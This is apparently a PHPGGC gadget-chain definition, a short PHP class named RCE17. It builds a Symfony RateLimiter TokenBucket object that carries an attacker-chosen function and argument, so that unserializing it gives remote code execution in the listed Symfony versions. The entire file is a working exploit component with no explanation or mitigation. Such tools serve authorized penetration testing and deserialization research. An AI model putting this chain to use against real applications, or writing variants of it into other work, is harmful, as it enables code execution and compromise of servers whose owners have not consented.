<?php

namespace GadgetChain\Symfony;

class RCE17 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '5.4.7 <= 5.4.59';
    public static $vector = '__unserialize';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Requires symfony/rate-limiter, symfony/http-foundation and
    symfony/dependency-injection. The lower bound is the version of symfony/rate-limiter.';

    public function generate(array $parameters)
    {
        return new \Symfony\Component\RateLimiter\Policy\TokenBucket(
            $parameters['function'],
            $parameters['parameter']
        );
    }
}
